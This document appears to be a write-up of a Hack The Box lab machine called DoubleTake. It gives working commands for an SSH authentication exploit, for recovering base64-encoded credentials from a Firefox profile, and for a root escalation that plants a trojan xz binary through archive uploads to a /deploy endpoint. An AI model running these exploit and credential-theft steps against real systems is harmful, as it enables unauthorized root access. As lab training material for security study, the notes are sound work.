# Assessment Field Notes: DoubleTake (Hack The Box)

![Hack The Box](https://img.shields.io/badge/Platform-Hack%20The%20Box-green?style=for-the-badge&logo=hackthebox)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=for-the-badge)
![OS](https://img.shields.io/badge/OS-Linux-blue?style=for-the-badge)
![Assessor](https://img.shields.io/badge/Assessor-araizcorp%20Security%20Labs-blue?style=for-the-badge)

Independent penetration testing notes for **DoubleTake** (Hack The Box), documented by **AraizCorp Security Labs** using our own tooling and verification workflow.

> **Tooling & Research:**
> - [`SALTPHANTOM-SSH` (`CVE-2026-123158`)](https://github.com/araizcorp/CVE-2026-123158-SALTPHANTOM-SSH)

---

## Engagement Summary

| Item | Observed Detail |
| :--- | :--- |
| **Target** | `10.129.248.123` (`doubletake.htb`) |
| **Exposed Services** | `22/tcp` (OpenSSH 10.6 on Alpine/musl), `80/tcp` (nginx 1.24.0, Basic Auth `Zentara`) |
| **Initial Foothold** | `alpine` container shell via `saltphantom_ssh.py` (`CVE-2026-123158`) |
| **Lateral Pivot** | `bob` via credentials recovered from Firefox profile `zentara.default` |
| **Host Escalation** | Docker archive decompression abuse (`CVE-2026-41567`) via `/deploy` |

---

## 1. Service Discovery

```bash
nmap -p- --min-rate=2000 -T4 10.129.248.123
nmap -sV -sC -p 22,80 10.129.248.123
```

Port `80/tcp` enforces HTTP Basic Authentication (`Zentara`), while `22/tcp` exposes OpenSSH 10.6 running inside an Alpine/musl environment.

![Service discovery](./images/step-06.png)

---

## 2. SSH Validation (`SALTPHANTOM-SSH`)

Using `saltphantom_ssh.py` against the `alpine` account confirmed the `CVE-2026-123158` authentication edge case on the second attempt of the same transport:

```bash
python saltphantom_ssh.py 10.129.248.123 -p 22 -u alpine -i
```

![SALTPHANTOM-SSH foothold](./images/step-04.png)

---

## 3. Container Enumeration & `bob` Pivot

Inside the container, searching user home directories uncovered a Firefox profile (`zentara.default`) with Base64-encoded credentials in `logins.json`:

```bash
find ~ -name logins.json
echo Ym9i | base64 -d
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d
ssh bob@10.129.248.123
```

User flag verified (`<REDACTED_USER_FLAG>`).

![Firefox profile enumeration](./images/step-01.png)
![Profile directory](./images/step-02.png)
![Recovered logins.json](./images/step-03.png)
![SSH access as bob](./images/step-05.png)
![User flag verification](./images/step-07.png)

---

## 4. Host Escape via `/deploy` (`CVE-2026-41567`)

With `bob`'s credentials, the `Zentara` web interface exposes `/deploy`, accepting `.tar` and `.tar.xz` archives. By staging a static `xz` binary into `/usr/bin/xz` (`workspace=/`) and triggering decompression with a `.tar.xz` payload (`workspace=/workspace`), the host daemon executed our binary as `root`:

```bash
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin && cp xz pkg/usr/bin/xz
tar -C pkg -cf plant.tar usr/bin/xz

curl -u bob:CorrectHorseBatteryStaple -F 'archive=@plant.tar' -F 'workspace=/' http://10.129.248.123/deploy
echo x > t && tar cf - t | xz > trigger.tar.xz
curl -u bob:CorrectHorseBatteryStaple -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy
```

Root flag verified on host (`<REDACTED_ROOT_FLAG>`).

![Static trojan xz compilation](./images/step-09.png)
![Packaging plant.tar](./images/step-10.png)
![Uploading plant.tar](./images/step-11.png)
![Triggering decompression](./images/step-12.png)
![Host root callback](./images/step-13.png)
![Root flag verification](./images/step-08.png)

---

## Remediation Checklist

- Patch `musl` / OpenSSH (`CVE-2026-123158`) and enforce key-only SSH (`PasswordAuthentication no`).
- Upgrade Docker Engine past `29.5.0` (`CVE-2026-41567`).
- Purge leftover browser credential stores from container images.
